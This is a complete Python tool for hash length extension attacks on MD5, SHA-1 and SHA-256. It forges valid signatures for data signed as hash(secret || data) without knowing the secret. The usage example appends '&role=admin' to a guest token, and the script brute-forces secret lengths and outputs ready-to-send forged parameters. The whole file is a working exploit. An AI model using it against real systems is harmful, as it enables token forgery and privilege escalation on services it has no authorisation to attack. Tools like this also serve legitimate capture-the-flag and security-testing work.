#!/usr/bin/env python3
"""Hash length extension for md5 / sha1 / sha256. Pure Python, no hashpump needed.

Vulnerable pattern:   sig = H(secret || data)        (NOT HMAC)
You know sig, data and (a guess of) len(secret). You get a valid sig for
    data || padding || append
without knowing the secret.

    python3 hash_ext.py sha256 <hex sig> <secret_len> 'user=guest' '&role=admin'
    python3 hash_ext.py sha256 <hex sig> 8-32 'user=guest' '&role=admin'      # try a range of lengths
    python3 hash_ext.py                                                        # self-test

Output: new signature + new data (hex, URL-encoded and Python bytes literal).
"""
import math
import struct
import sys
from urllib.parse import quote_from_bytes

M32 = 0xFFFFFFFF


def rol(x, n):
    return ((x << n) | (x >> (32 - n))) & M32


def ror(x, n):
    return ((x >> n) | (x << (32 - n))) & M32


# ------------------------------------------------------------------ MD5
_MD5_S = [7, 12, 17, 22] * 4 + [5, 9, 14, 20] * 4 + [4, 11, 16, 23] * 4 + [6, 10, 15, 21] * 4
_MD5_K = [int(abs(math.sin(i + 1)) * 2 ** 32) & M32 for i in range(64)]


def md5_compress(state, block):
    a, b, c, d = state
    m = struct.unpack("<16I", block)
    for i in range(64):
        if i < 16:
            f, g = (b & c) | (~b & d), i
        elif i < 32:
            f, g = (d & b) | (~d & c), (5 * i + 1) % 16
        elif i < 48:
            f, g = b ^ c ^ d, (3 * i + 5) % 16
        else:
            f, g = c ^ (b | (~d & M32)), (7 * i) % 16
        f = (f + a + _MD5_K[i] + m[g]) & M32
        a, d, c, b = d, c, b, (b + rol(f, _MD5_S[i])) & M32
    return [(x + y) & M32 for x, y in zip(state, (a, b, c, d))]


# ------------------------------------------------------------------ SHA-1
def sha1_compress(state, block):
    w = list(struct.unpack(">16I", block))
    for i in range(16, 80):
        w.append(rol(w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16], 1))
    a, b, c, d, e = state
    for i in range(80):
        if i < 20:
            f, k = (b & c) | (~b & d), 0x5A827999
        elif i < 40:
            f, k = b ^ c ^ d, 0x6ED9EBA1
        elif i < 60:
            f, k = (b & c) | (b & d) | (c & d), 0x8F1BBCDC
        else:
            f, k = b ^ c ^ d, 0xCA62C1D6
        a, b, c, d, e = (rol(a, 5) + f + e + k + w[i]) & M32, a, rol(b, 30), c, d
    return [(x + y) & M32 for x, y in zip(state, (a, b, c, d, e))]


# ------------------------------------------------------------------ SHA-256
def _primes(n):
    ps, c = [], 2
    while len(ps) < n:
        if all(c % p for p in ps):
            ps.append(c)
        c += 1
    return ps


def _icbrt_frac32(p):
    """floor(frac(cbrt(p)) * 2^32) with integers only (no float rounding risk)."""
    target = p << 96                       # (cbrt(p) * 2^32)^3
    lo, hi = 0, 1 << 36
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if mid ** 3 <= target:
            lo = mid
        else:
            hi = mid - 1
    return lo & M32


_SHA256_K = [_icbrt_frac32(p) for p in _primes(64)]


def sha256_compress(state, block):
    w = list(struct.unpack(">16I", block))
    for i in range(16, 64):
        s0 = ror(w[i - 15], 7) ^ ror(w[i - 15], 18) ^ (w[i - 15] >> 3)
        s1 = ror(w[i - 2], 17) ^ ror(w[i - 2], 19) ^ (w[i - 2] >> 10)
        w.append((w[i - 16] + s0 + w[i - 7] + s1) & M32)
    a, b, c, d, e, f, g, h = state
    for i in range(64):
        s1 = ror(e, 6) ^ ror(e, 11) ^ ror(e, 25)
        ch = (e & f) ^ (~e & g)
        t1 = (h + s1 + ch + _SHA256_K[i] + w[i]) & M32
        s0 = ror(a, 2) ^ ror(a, 13) ^ ror(a, 22)
        maj = (a & b) ^ (a & c) ^ (b & c)
        t2 = (s0 + maj) & M32
        a, b, c, d, e, f, g, h = (t1 + t2) & M32, a, b, c, (d + t1) & M32, e, f, g
    return [(x + y) & M32 for x, y in zip(state, (a, b, c, d, e, f, g, h))]


ALGOS = {  # name: (compress, state words, endian)
    "md5": (md5_compress, 4, "<"),
    "sha1": (sha1_compress, 5, ">"),
    "sha256": (sha256_compress, 8, ">"),
}


def glue(msg_len, endian):
    """The padding the hash appended after a message of msg_len bytes."""
    pad = b"\x80" + b"\x00" * ((55 - msg_len) % 64)
    return pad + struct.pack(endian + "Q", msg_len * 8)


def extend(algo, sig_hex, secret_len, data, append):
    """Return (new_sig_hex, new_data) so that H(secret || new_data) == new_sig."""
    compress, nwords, endian = ALGOS[algo]
    data = data.encode() if isinstance(data, str) else data
    append = append.encode() if isinstance(append, str) else append
    state = list(struct.unpack(f"{endian}{nwords}I", bytes.fromhex(sig_hex)))
    padding = glue(secret_len + len(data), endian)
    processed = secret_len + len(data) + len(padding)           # multiple of 64
    tail = append + glue(processed + len(append), endian)
    for i in range(0, len(tail), 64):
        state = compress(state, tail[i:i + 64])
    return struct.pack(f"{endian}{nwords}I", *state).hex(), data + padding + append


def _selftest():
    import hashlib
    import os
    for algo in ALGOS:
        for klen in (1, 13, 16, 55, 56, 64, 100):
            secret, data, app = os.urandom(klen), b"user=guest&x=" + os.urandom(7).hex().encode(), b"&role=admin"
            sig = hashlib.new(algo, secret + data).hexdigest()
            new_sig, new_data = extend(algo, sig, klen, data, app)
            assert hashlib.new(algo, secret + new_data).hexdigest() == new_sig, (algo, klen)
    print("self-test OK: md5, sha1, sha256 extensions verified against hashlib")


if __name__ == "__main__":
    if len(sys.argv) < 6:
        _selftest()
        sys.exit(0)
    algo, sig, klen, data, app = sys.argv[1:6]
    lo, _, hi = klen.partition("-")
    for n in range(int(lo), int(hi or lo) + 1):
        new_sig, new_data = extend(algo, sig, n, data, app)
        print(f"# secret_len={n}\nsig  = {new_sig}\nurl  = {quote_from_bytes(new_data)}\nhex  = {new_data.hex()}\nrepr = {new_data!r}\n")
